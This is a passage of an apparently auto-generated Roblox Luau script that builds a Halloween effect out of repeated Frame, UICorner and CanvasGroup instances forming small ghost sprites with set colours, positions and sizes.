G.UICorner_117.CornerRadius = UDim.new(0, 11)
G.UICorner_117.Parent = G.Frame_166

-- Frame_167 (Frame)
G.Frame_167 = Instance.new("Frame")
G.Frame_167.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_167.BorderSizePixel = 0
G.Frame_167.Position = UDim2.new(0, 9, 0, 28)
G.Frame_167.Size = UDim2.new(0, 6, 0, 7)
G.Frame_167.ZIndex = 2
G.Frame_167.Parent = G.CanvasGroup_4

-- UICorner_118 (UICorner)
G.UICorner_118 = Instance.new("UICorner")
G.UICorner_118.CornerRadius = UDim.new(0, 9999)
G.UICorner_118.Parent = G.Frame_167

-- Frame_168 (Frame)
G.Frame_168 = Instance.new("Frame")
G.Frame_168.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_168.BorderSizePixel = 0
G.Frame_168.Position = UDim2.new(0, 14, 0, 28)
G.Frame_168.Size = UDim2.new(0, 6, 0, 7)
G.Frame_168.ZIndex = 2
G.Frame_168.Parent = G.CanvasGroup_4

-- UICorner_119 (UICorner)
G.UICorner_119 = Instance.new("UICorner")
G.UICorner_119.CornerRadius = UDim.new(0, 9999)
G.UICorner_119.Parent = G.Frame_168

-- Frame_169 (Frame)
G.Frame_169 = Instance.new("Frame")
G.Frame_169.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_169.BorderSizePixel = 0
G.Frame_169.Position = UDim2.new(0, 19, 0, 28)
G.Frame_169.Size = UDim2.new(0, 6, 0, 7)
G.Frame_169.ZIndex = 2
G.Frame_169.Parent = G.CanvasGroup_4

-- UICorner_120 (UICorner)
G.UICorner_120 = Instance.new("UICorner")
G.UICorner_120.CornerRadius = UDim.new(0, 9999)
G.UICorner_120.Parent = G.Frame_169

-- Frame_170 (Frame)
G.Frame_170 = Instance.new("Frame")
G.Frame_170.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_170.BorderSizePixel = 0
G.Frame_170.Position = UDim2.new(0, 24, 0, 28)
G.Frame_170.Size = UDim2.new(0, 6, 0, 7)
G.Frame_170.ZIndex = 2
G.Frame_170.Parent = G.CanvasGroup_4

-- UICorner_121 (UICorner)
G.UICorner_121 = Instance.new("UICorner")
G.UICorner_121.CornerRadius = UDim.new(0, 9999)
G.UICorner_121.Parent = G.Frame_170

-- Frame_171 (Frame)
G.Frame_171 = Instance.new("Frame")
G.Frame_171.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_171.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_171.BorderSizePixel = 0
G.Frame_171.Position = UDim2.new(0, 8, 0, 20)
G.Frame_171.Size = UDim2.new(0, 8, 0, 4)
G.Frame_171.ZIndex = 2
G.Frame_171.Parent = G.CanvasGroup_4

-- UICorner_122 (UICorner)
G.UICorner_122 = Instance.new("UICorner")
G.UICorner_122.CornerRadius = UDim.new(0, 9999)
G.UICorner_122.Parent = G.Frame_171

-- Frame_172 (Frame)
G.Frame_172 = Instance.new("Frame")
G.Frame_172.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_172.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_172.BorderSizePixel = 0
G.Frame_172.Position = UDim2.new(0, 32, 0, 20)
G.Frame_172.Size = UDim2.new(0, 8, 0, 4)
G.Frame_172.ZIndex = 2
G.Frame_172.Parent = G.CanvasGroup_4

-- UICorner_123 (UICorner)
G.UICorner_123 = Instance.new("UICorner")
G.UICorner_123.CornerRadius = UDim.new(0, 9999)
G.UICorner_123.Parent = G.Frame_172

-- Frame_173 (Frame)
G.Frame_173 = Instance.new("Frame")
G.Frame_173.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_173.BorderSizePixel = 0
G.Frame_173.Position = UDim2.new(0, 14, 0, 13)
G.Frame_173.Size = UDim2.new(0, 4, 0, 6)
G.Frame_173.ZIndex = 3
G.Frame_173.Parent = G.CanvasGroup_4

-- UICorner_124 (UICorner)
G.UICorner_124 = Instance.new("UICorner")
G.UICorner_124.CornerRadius = UDim.new(0, 9999)
G.UICorner_124.Parent = G.Frame_173

-- Frame_174 (Frame)
G.Frame_174 = Instance.new("Frame")
G.Frame_174.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_174.BorderSizePixel = 0
G.Frame_174.Position = UDim2.new(0, 22, 0, 13)
G.Frame_174.Size = UDim2.new(0, 4, 0, 6)
G.Frame_174.ZIndex = 3
G.Frame_174.Parent = G.CanvasGroup_4

-- UICorner_125 (UICorner)
G.UICorner_125 = Instance.new("UICorner")
G.UICorner_125.CornerRadius = UDim.new(0, 9999)
G.UICorner_125.Parent = G.Frame_174

-- Frame_175 (Frame)
G.Frame_175 = Instance.new("Frame")
G.Frame_175.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_175.BorderSizePixel = 0
G.Frame_175.Position = UDim2.new(0, 18, 0, 22)
G.Frame_175.Size = UDim2.new(0, 4, 0, 4)
G.Frame_175.ZIndex = 3
G.Frame_175.Parent = G.CanvasGroup_4

-- UICorner_126 (UICorner)
G.UICorner_126 = Instance.new("UICorner")
G.UICorner_126.CornerRadius = UDim.new(0, 9999)
G.UICorner_126.Parent = G.Frame_175

-- CanvasGroup_5 (CanvasGroup)
G.CanvasGroup_5 = Instance.new("CanvasGroup")
G.CanvasGroup_5.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_5.BackgroundTransparency = 1
G.CanvasGroup_5.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_5.Visible = false
G.CanvasGroup_5.ZIndex = 4
G.CanvasGroup_5.GroupTransparency = 1
G.CanvasGroup_5.Parent = G.HalloweenFx

-- UIScale_11 (UIScale)
G.UIScale_11 = Instance.new("UIScale")
G.UIScale_11.Parent = G.CanvasGroup_5

-- Frame_176 (Frame)
G.Frame_176 = Instance.new("Frame")
G.Frame_176.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_176.BackgroundTransparency = 0.86000001430511475
G.Frame_176.BorderSizePixel = 0
G.Frame_176.Position = UDim2.new(0, 2, 0, 3)
G.Frame_176.Size = UDim2.new(0, 36, 0, 36)
G.Frame_176.Parent = G.CanvasGroup_5

-- UICorner_127 (UICorner)
G.UICorner_127 = Instance.new("UICorner")
G.UICorner_127.CornerRadius = UDim.new(0, 9999)
G.UICorner_127.Parent = G.Frame_176

-- Frame_177 (Frame)
G.Frame_177 = Instance.new("Frame")
G.Frame_177.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_177.BorderSizePixel = 0
G.Frame_177.Position = UDim2.new(0, 9, 0, 7)
G.Frame_177.Size = UDim2.new(0, 22, 0, 26)
G.Frame_177.ZIndex = 2
G.Frame_177.Parent = G.CanvasGroup_5

-- UICorner_128 (UICorner)
G.UICorner_128 = Instance.new("UICorner")
G.UICorner_128.CornerRadius = UDim.new(0, 11)
G.UICorner_128.Parent = G.Frame_177

-- Frame_178 (Frame)
G.Frame_178 = Instance.new("Frame")
G.Frame_178.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_178.BorderSizePixel = 0
G.Frame_178.Position = UDim2.new(0, 9, 0, 28)
G.Frame_178.Size = UDim2.new(0, 6, 0, 7)
G.Frame_178.ZIndex = 2
G.Frame_178.Parent = G.CanvasGroup_5

-- UICorner_129 (UICorner)
G.UICorner_129 = Instance.new("UICorner")
G.UICorner_129.CornerRadius = UDim.new(0, 9999)
G.UICorner_129.Parent = G.Frame_178

-- Frame_179 (Frame)
G.Frame_179 = Instance.new("Frame")
G.Frame_179.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_179.BorderSizePixel = 0
G.Frame_179.Position = UDim2.new(0, 14, 0, 28)
G.Frame_179.Size = UDim2.new(0, 6, 0, 7)
G.Frame_179.ZIndex = 2
G.Frame_179.Parent = G.CanvasGroup_5

-- UICorner_130 (UICorner)
G.UICorner_130 = Instance.new("UICorner")
G.UICorner_130.CornerRadius = UDim.new(0, 9999)
G.UICorner_130.Parent = G.Frame_179

-- Frame_180 (Frame)
G.Frame_180 = Instance.new("Frame")
G.Frame_180.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_180.BorderSizePixel = 0
G.Frame_180.Position = UDim2.new(0, 19, 0, 28)
G.Frame_180.Size = UDim2.new(0, 6, 0, 7)
G.Frame_180.ZIndex = 2
G.Frame_180.Parent = G.CanvasGroup_5

-- UICorner_131 (UICorner)
G.UICorner_131 = Instance.new("UICorner")
G.UICorner_131.CornerRadius = UDim.new(0, 9999)
G.UICorner_131.Parent = G.Frame_180

-- Frame_181 (Frame)
G.Frame_181 = Instance.new("Frame")
G.Frame_181.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_181.BorderSizePixel = 0
G.Frame_181.Position = UDim2.new(0, 24, 0, 28)
G.Frame_181.Size = UDim2.new(0, 6, 0, 7)
G.Frame_181.ZIndex = 2
G.Frame_181.Parent = G.CanvasGroup_5

-- UICorner_132 (UICorner)
G.UICorner_132 = Instance.new("UICorner")
G.UICorner_132.CornerRadius = UDim.new(0, 9999)
G.UICorner_132.Parent = G.Frame_181

-- Frame_182 (Frame)
G.Frame_182 = Instance.new("Frame")
G.Frame_182.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_182.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_182.BorderSizePixel = 0
G.Frame_182.Position = UDim2.new(0, 8, 0, 20)
G.Frame_182.Size = UDim2.new(0, 8, 0, 4)
G.Frame_182.ZIndex = 2
G.Frame_182.Parent = G.CanvasGroup_5

-- UICorner_133 (UICorner)
G.UICorner_133 = Instance.new("UICorner")
G.UICorner_133.CornerRadius = UDim.new(0, 9999)
G.UICorner_133.Parent = G.Frame_182

-- Frame_183 (Frame)
G.Frame_183 = Instance.new("Frame")
G.Frame_183.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_183.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_183.BorderSizePixel = 0
G.Frame_183.Position = UDim2.new(0, 32, 0, 20)
G.Frame_183.Size = UDim2.new(0, 8, 0, 4)
G.Frame_183.ZIndex = 2
G.Frame_183.Parent = G.CanvasGroup_5

-- UICorner_134 (UICorner)
G.UICorner_134 = Instance.new("UICorner")
G.UICorner_134.CornerRadius = UDim.new(0, 9999)
G.UICorner_134.Parent = G.Frame_183

-- Frame_184 (Frame)
G.Frame_184 = Instance.new("Frame")
G.Frame_184.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_184.BorderSizePixel = 0
G.Frame_184.Position = UDim2.new(0, 14, 0, 13)
G.Frame_184.Size = UDim2.new(0, 4, 0, 6)
G.Frame_184.ZIndex = 3
G.Frame_184.Parent = G.CanvasGroup_5

-- UICorner_135 (UICorner)
G.UICorner_135 = Instance.new("UICorner")
G.UICorner_135.CornerRadius = UDim.new(0, 9999)
G.UICorner_135.Parent = G.Frame_184

-- Frame_185 (Frame)
G.Frame_185 = Instance.new("Frame")
G.Frame_185.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_185.BorderSizePixel = 0
G.Frame_185.Position = UDim2.new(0, 22, 0, 13)
G.Frame_185.Size = UDim2.new(0, 4, 0, 6)
G.Frame_185.ZIndex = 3
G.Frame_185.Parent = G.CanvasGroup_5

-- UICorner_136 (UICorner)
G.UICorner_136 = Instance.new("UICorner")
G.UICorner_136.CornerRadius = UDim.new(0, 9999)
G.UICorner_136.Parent = G.Frame_185

-- Frame_186 (Frame)
G.Frame_186 = Instance.new("Frame")
G.Frame_186.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_186.BorderSizePixel = 0
G.Frame_186.Position = UDim2.new(0, 18, 0, 22)
G.Frame_186.Size = UDim2.new(0, 4, 0, 4)
G.Frame_186.ZIndex = 3
G.Frame_186.Parent = G.CanvasGroup_5

-- UICorner_137 (UICorner)
G.UICorner_137 = Instance.new("UICorner")
G.UICorner_137.CornerRadius = UDim.new(0, 9999)
G.UICorner_137.Parent = G.Frame_186

-- CanvasGroup_6 (CanvasGroup)
G.CanvasGroup_6 = Instance.new("CanvasGroup")
G.CanvasGroup_6.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_6.BackgroundTransparency = 1
G.CanvasGroup_6.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_6.Visible = false
G.CanvasGroup_6.ZIndex = 4
G.CanvasGroup_6.GroupTransparency = 1
G.CanvasGroup_6.Parent = G.HalloweenFx

-- UIScale_12 (UIScale)
G.UIScale_12 = Instance.new("UIScale")
G.UIScale_12.Parent = G.CanvasGroup_6

-- Frame_187 (Frame)
G.Frame_187 = Instance.new("Frame")
G.Frame_187.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_187.BackgroundTransparency = 0.86000001430511475
G.Frame_187.BorderSizePixel = 0
G.Frame_187.Position = UDim2.new(0, 2, 0, 3)
G.Frame_187.Size = UDim2.new(0, 36, 0, 36)
G.Frame_187.Parent = G.CanvasGroup_6

-- UICorner_138 (UICorner)
G.UICorner_138 = Instance.new("UICorner")
G.UICorner_138.CornerRadius = UDim.new(0, 9999)
G.UICorner_138.Parent = G.Frame_187

-- Frame_188 (Frame)
G.Frame_188 = Instance.new("Frame")
G.Frame_188.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_188.BorderSizePixel = 0
G.Frame_188.Position = UDim2.new(0, 9, 0, 7)
G.Frame_188.Size = UDim2.new(0, 22, 0, 26)
G.Frame_188.ZIndex = 2
G.Frame_188.Parent = G.CanvasGroup_6

-- UICorner_139 (UICorner)
G.UICorner_139 = Instance.new("UICorner")
G.UICorner_139.CornerRadius = UDim.new(0, 11)
G.UICorner_139.Parent = G.Frame_188

-- Frame_189 (Frame)
G.Frame_189 = Instance.new("Frame")
G.Frame_189.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_189.BorderSizePixel = 0
G.Frame_189.Position = UDim2.new(0, 9, 0, 28)
G.Frame_189.Size = UDim2.new(0, 6, 0, 7)
G.Frame_189.ZIndex = 2
G.Frame_189.Parent = G.CanvasGroup_6

-- UICorner_140 (UICorner)
G.UICorner_140 = Instance.new("UICorner")
G.UICorner_140.CornerRadius = UDim.new(0, 9999)
G.UICorner_140.Parent = G.Frame_189

-- Frame_190 (Frame)
G.Frame_190 = Instance.new("Frame")
G.Frame_190.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_190.BorderSizePixel = 0
G.Frame_190.Position = UDim2.new(0, 14, 0, 28)
G.Frame_190.Size = UDim2.new(0, 6, 0, 7)
G.Frame_190.ZIndex = 2
G.Frame_190.Parent = G.CanvasGroup_6

-- UICorner_141 (UICorner)
G.UICorner_141 = Instance.new("UICorner")
G.UICorner_141.CornerRadius = UDim.new(0, 9999)
G.UICorner_141.Parent = G.Frame_190

-- Frame_191 (Frame)
G.Frame_191 = Instance.new("Frame")
G.Frame_191.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_191.BorderSizePixel = 0
G.Frame_191.Position = UDim2.new(0, 19, 0, 28)
G.Frame_191.Size = UDim2.new(0, 6, 0, 7)
G.Frame_191.ZIndex = 2
G.Frame_191.Parent = G.CanvasGroup_6

-- UICorner_142 (UICorner)
G.UICorner_142 = Instance.new("UICorner")
G.UICorner_142.CornerRadius = UDim.new(0, 9999)
G.UICorner_142.Parent = G.Frame_191

-- Frame_192 (Frame)
G.Frame_192 = Instance.new("Frame")
G.Frame_192.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_192.BorderSizePixel = 0
G.Frame_192.Position = UDim2.new(0, 24, 0, 28)
G.Frame_192.Size = UDim2.new(0, 6, 0, 7)
G.Frame_192.ZIndex = 2
G.Frame_192.Parent = G.CanvasGroup_6

-- UICorner_143 (UICorner)
G.UICorner_143 = Instance.new("UICorner")
G.UICorner_143.CornerRadius = UDim.new(0, 9999)
G.UICorner_143.Parent = G.Frame_192

-- Frame_193 (Frame)
G.Frame_193 = Instance.new("Frame")
G.Frame_193.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_193.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_193.BorderSizePixel = 0
G.Frame_193.Position = UDim2.new(0, 8, 0, 20)
G.Frame_193.Size = UDim2.new(0, 8, 0, 4)
G.Frame_193.ZIndex = 2
G.Frame_193.Parent = G.CanvasGroup_6

-- UICorner_144 (UICorner)
G.UICorner_144 = Instance.new("UICorner")
G.UICorner_144.CornerRadius = UDim.new(0, 9999)
G.UICorner_144.Parent = G.Frame_193

-- Frame_194 (Frame)
G.Frame_194 = Instance.new("Frame")
G.Frame_194.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_194.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_194.BorderSizePixel = 0
G.Frame_194.Position = UDim2.new(0, 32, 0, 20)
G.Frame_194.Size = UDim2.new(0, 8, 0, 4)
G.Frame_194.ZIndex = 2
G.Frame_194.Parent = G.CanvasGroup_6

-- UICorner_145 (UICorner)
G.UICorner_145 = Instance.new("UICorner")
G.UICorner_145.CornerRadius = UDim.new(0, 9999)
G.UICorner_145.Parent = G.Frame_194

-- Frame_195 (Frame)
G.Frame_195 = Instance.new("Frame")
G.Frame_195.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_195.BorderSizePixel = 0
G.Frame_195.Position = UDim2.new(0, 14, 0, 13)
G.Frame_195.Size = UDim2.new(0, 4, 0, 6)
G.Frame_195.ZIndex = 3
G.Frame_195.Parent = G.CanvasGroup_6

-- UICorner_146 (UICorner)
G.UICorner_146 = Instance.new("UICorner")
G.UICorner_146.CornerRadius = UDim.new(0, 9999)
G.UICorner_146.Parent = G.Frame_195

-- Frame_196 (Frame)
G.Frame_196 = Instance.new("Frame")
G.Frame_196.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_196.BorderSizePixel = 0
G.Frame_196.Position = UDim2.new(0, 22, 0, 13)
G.Frame_196.Size = UDim2.new(0, 4, 0, 6)
G.Frame_196.ZIndex = 3
G.Frame_196.Parent = G.CanvasGroup_6

-- UICorner_147 (UICorner)
G.UICorner_147 = Instance.new("UICorner")
G.UICorner_147.CornerRadius = UDim.new(0, 9999)
G.UICorner_147.Parent = G.Frame_196

-- Frame_197 (Frame)
G.Frame_197 = Instance.new("Frame")
G.Frame_197.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_197.BorderSizePixel = 0
G.Frame_197.Position = UDim2.new(0, 18, 0, 22)
G.Frame_197.Size = UDim2.new(0, 4, 0, 4)
G.Frame_197.ZIndex = 3
G.Frame_197.Parent = G.CanvasGroup_6

-- UICorner_148 (UICorner)
G.UICorner_148 = Instance.new("UICorner")
G.UICorner_148.CornerRadius = UDim.new(0, 9999)
G.UICorner_148.Parent = G.Frame_197

-- CanvasGroup_7 (CanvasGroup)
G.CanvasGroup_7 = Instance.new("CanvasGroup")
G.CanvasGroup_7.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_7.BackgroundTransparency = 1
G.CanvasGroup_7.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_7.Visible = false
G.CanvasGroup_7.ZIndex = 4
G.CanvasGroup_7.GroupTransparency = 1
G.CanvasGroup_7.Parent = G.HalloweenFx

-- UIScale_13 (UIScale)
G.UIScale_13 = Instance.new("UIScale")
G.UIScale_13.Parent = G.CanvasGroup_7

-- Frame_198 (Frame)
G.Frame_198 = Instance.new("Frame")
G.Frame_198.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_198.BackgroundTransparency = 0.86000001430511475
G.Frame_198.BorderSizePixel = 0
G.Frame_198.Position = UDim2.new(0, 2, 0, 3)
G.Frame_198.Size = UDim2.new(0, 36, 0, 36)
G.Frame_198.Parent = G.CanvasGroup_7

-- UICorner_149 (UICorner)
G.UICorner_149 = Instance.new("UICorner")
G.UICorner_149.CornerRadius = UDim.new(0, 9999)
G.UICorner_149.Parent = G.Frame_198

-- Frame_199 (Frame)
G.Frame_199 = Instance.new("Frame")
G.Frame_199.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_199.BorderSizePixel = 0
G.Frame_199.Position = UDim2.new(0, 9, 0, 7)
G.Frame_199.Size = UDim2.new(0, 22, 0, 26)
G.Frame_199.ZIndex = 2
G.Frame_199.Parent = G.CanvasGroup_7

-- UICorner_150 (UICorner)
G.UICorner_150 = Instance.new("UICorner")
G.UICorner_150.CornerRadius = UDim.new(0, 11)
G.UICorner_150.Parent = G.Frame_199

-- Frame_200 (Frame)
G.Frame_200 = Instance.new("Frame")
G.Frame_200.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_200.BorderSizePixel = 0
G.Frame_200.Position = UDim2.new(0, 9, 0, 28)
G.Frame_200.Size = UDim2.new(0, 6, 0, 7)
G.Frame_200.ZIndex = 2
G.Frame_200.Parent = G.CanvasGroup_7

-- UICorner_151 (UICorner)
G.UICorner_151 = Instance.new("UICorner")
G.UICorner_151.CornerRadius = UDim.new(0, 9999)
G.UICorner_151.Parent = G.Frame_200

-- Frame_201 (Frame)
G.Frame_201 = Instance.new("Frame")
G.Frame_201.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_201.BorderSizePixel = 0
G.Frame_201.Position = UDim2.new(0, 14, 0, 28)
G.Frame_201.Size = UDim2.new(0, 6, 0, 7)
G.Frame_201.ZIndex = 2
G.Frame_201.Parent = G.CanvasGroup_7

-- UICorner_152 (UICorner)
G.UICorner_152 = Instance.new("UICorner")
G.UICorner_152.CornerRadius = UDim.new(0, 9999)
G.UICorner_152.Parent = G.Frame_201

-- Frame_202 (Frame)
G.Frame_202 = Instance.new("Frame")
G.Frame_202.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_202.BorderSizePixel = 0
G.Frame_202.Position = UDim2.new(0, 19, 0, 28)
G.Frame_202.Size = UDim2.new(0, 6, 0, 7)
G.Frame_202.ZIndex = 2
G.Frame_202.Parent = G.CanvasGroup_7

-- UICorner_153 (UICorner)
G.UICorner_153 = Instance.new("UICorner")
G.UICorner_153.CornerRadius = UDim.new(0, 9999)
G.UICorner_153.Parent = G.Frame_202

-- Frame_203 (Frame)
G.Frame_203 = Instance.new("Frame")
G.Frame_203.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_203.BorderSizePixel = 0
G.Frame_203.Position = UDim2.new(0, 24, 0, 28)
G.Frame_203.Size = UDim2.new(0, 6, 0, 7)
G.Frame_203.ZIndex = 2
G.Frame_203.Parent = G.CanvasGroup_7

-- UICorner_154 (UICorner)
G.UICorner_154 = Instance.new("UICorner")
G.UICorner_154.CornerRadius = UDim.new(0, 9999)
G.UICorner_154.Parent = G.Frame_203

-- Frame_204 (Frame)
G.Frame_204 = Instance.new("Frame")
G.Frame_204.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_204.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_204.BorderSizePixel = 0
G.Frame_204.Position = UDim2.new(0, 8, 0, 20)
G.Frame_204.Size = UDim2.new(0, 8, 0, 4)
G.Frame_204.ZIndex = 2
G.Frame_204.Parent = G.CanvasGroup_7

-- UICorner_155 (UICorner)
G.UICorner_155 = Instance.new("UICorner")
G.UICorner_155.CornerRadius = UDim.new(0, 9999)
G.UICorner_155.Parent = G.Frame_204

-- Frame_205 (Frame)
G.Frame_205 = Instance.new("Frame")
G.Frame_205.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_205.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_205.BorderSizePixel = 0
G.Frame_205.Position = UDim2.new(0, 32, 0, 20)
G.Frame_205.Size = UDim2.new(0, 8, 0, 4)
G.Frame_205.ZIndex = 2
G.Frame_205.Parent = G.CanvasGroup_7

-- UICorner_156 (UICorner)
G.UICorner_156 = Instance.new("UICorner")
G.UICorner_156.CornerRadius = UDim.new(0, 9999)
G.UICorner_156.Parent = G.Frame_205

-- Frame_206 (Frame)
G.Frame_206 = Instance.new("Frame")
G.Frame_206.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_206.BorderSizePixel = 0
G.Frame_206.Position = UDim2.new(0, 14, 0, 13)
G.Frame_206.Size = UDim2.new(0, 4, 0, 6)
G.Frame_206.ZIndex = 3
G.Frame_206.Parent = G.CanvasGroup_7

-- UICorner_157 (UICorner)
G.UICorner_157 = Instance.new("UICorner")
G.UICorner_157.CornerRadius = UDim.new(0, 9999)
G.UICorner_157.Parent = G.Frame_206

-- Frame_207 (Frame)
G.Frame_207 = Instance.new("Frame")
G.Frame_207.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_207.BorderSizePixel = 0
G.Frame_207.Position = UDim2.new(0, 22, 0, 13)
G.Frame_207.Size = UDim2.new(0, 4, 0, 6)
G.Frame_207.ZIndex = 3
G.Frame_207.Parent = G.CanvasGroup_7

-- UICorner_158 (UICorner)
G.UICorner_158 = Instance.new("UICorner")
G.UICorner_158.CornerRadius = UDim.new(0, 9999)
G.UICorner_158.Parent = G.Frame_207

-- Frame_208 (Frame)
G.Frame_208 = Instance.new("Frame")
G.Frame_208.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_208.BorderSizePixel = 0
G.Frame_208.Position = UDim2.new(0, 18, 0, 22)
G.Frame_208.Size = UDim2.new(0, 4, 0, 4)
G.Frame_208.ZIndex = 3
G.Frame_208.Parent = G.CanvasGroup_7

-- UICorner_159 (UICorner)
G.UICorner_159 = Instance.new("UICorner")
G.UICorner_159.CornerRadius = UDim.new(0, 9999)
G.UICorner_159.Parent = G.Frame_208

-- Frame_209 (Frame)
G.Frame_209 = Instance.new("Frame")
G.Frame_209.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_209.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_209.BackgroundTransparency = 1
G.Frame_209.BorderSizePixel = 0
G.Frame_209.Visible = false
G.Frame_209.ZIndex = 3
G.Frame_209.Parent = G.HalloweenFx

-- UICorner_160 (UICorner)
G.UICorner_160 = Instance.new("UICorner")
G.UICorner_160.CornerRadius = UDim.new(0, 9999)
G.UICorner_160.Parent = G.Frame_209

-- Frame_210 (Frame)
G.Frame_210 = Instance.new("Frame")
G.Frame_210.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_210.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_210.BackgroundTransparency = 1
G.Frame_210.BorderSizePixel = 0
G.Frame_210.Visible = false
G.Frame_210.ZIndex = 3
G.Frame_210.Parent = G.HalloweenFx

-- UICorner_161 (UICorner)
G.UICorner_161 = Instance.new("UICorner")
G.UICorner_161.CornerRadius = UDim.new(0, 9999)
G.UICorner_161.Parent = G.Frame_210

-- Frame_211 (Frame)
G.Frame_211 = Instance.new("Frame")
G.Frame_211.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_211.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_211.BackgroundTransparency = 1
G.Frame_211.BorderSizePixel = 0
G.Frame_211.Visible = false
G.Frame_211.ZIndex = 3
G.Frame_211.Parent = G.HalloweenFx

-- UICorner_162 (UICorner)
G.UICorner_162 = Instance.new("UICorner")
G.UICorner_162.CornerRadius = UDim.new(0, 9999)
G.UICorner_162.Parent = G.Frame_211

-- Frame_212 (Frame)
G.Frame_212 = Instance.new("Frame")
G.Frame_212.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_212.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_212.BackgroundTransparency = 1
G.Frame_212.BorderSizePixel = 0
G.Frame_212.Visible = false
G.Frame_212.ZIndex = 3
G.Frame_212.Parent = G.HalloweenFx

-- UICorner_163 (UICorner)
G.UICorner_163 = Instance.new("UICorner")
G.UICorner_163.CornerRadius = UDim.new(0, 9999)
G.UICorner_163.Parent = G.Frame_212

-- Frame_213 (Frame)
G.Frame_213 = Instance.new("Frame")
G.Frame_213.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_213.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_213.BackgroundTransparency = 1
G.Frame_213.BorderSizePixel = 0
G.Frame_213.Visible = false
G.Frame_213.ZIndex = 3
G.Frame_213.Parent = G.HalloweenFx

-- UICorner_164 (UICorner)
G.UICorner_164 = Instance.new("UICorner")
G.UICorner_164.CornerRadius = UDim.new(0, 9999)
G.UICorner_164.Parent = G.Frame_213

-- Frame_214 (Frame)
G.Frame_214 = Instance.new("Frame")
G.Frame_214.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_214.BackgroundColor3 = Color3.fromRGB(170, 158, 196)
G.Frame_214.BackgroundTransparency = 1
G.Frame_214.BorderSizePixel = 0
G.Frame_214.Visible = false
G.Frame_214.ZIndex = 3
G.Frame_214.Parent = G.HalloweenFx

-- UICorner_165 (UICorner)
G.UICorner_165 = Instance.new("UICorner")
G.UICorner_165.CornerRadius = UDim.new(0, 9999)
G.UICorner_165.Parent = G.Frame_214

-- Frame_215 (Frame)
G.Frame_215 = Instance.new("Frame")
G.Frame_215.BackgroundColor3 = Color3.fromRGB(200, 190, 212)
G.Frame_215.BackgroundTransparency = 0.55000001192092896
G.Frame_215.BorderSizePixel = 0
G.Frame_215.Position = UDim2.new(0, 276, 0, 44)
G.Frame_215.Size = UDim2.new(0, 1, 0, 24)
G.Frame_215.Parent = G.HalloweenFx

-- Frame_216 (Frame)
G.Frame_216 = Instance.new("Frame")
G.Frame_216.AnchorPoint = Vector2.new(0.5, 0)
G.Frame_216.BackgroundTransparency = 1
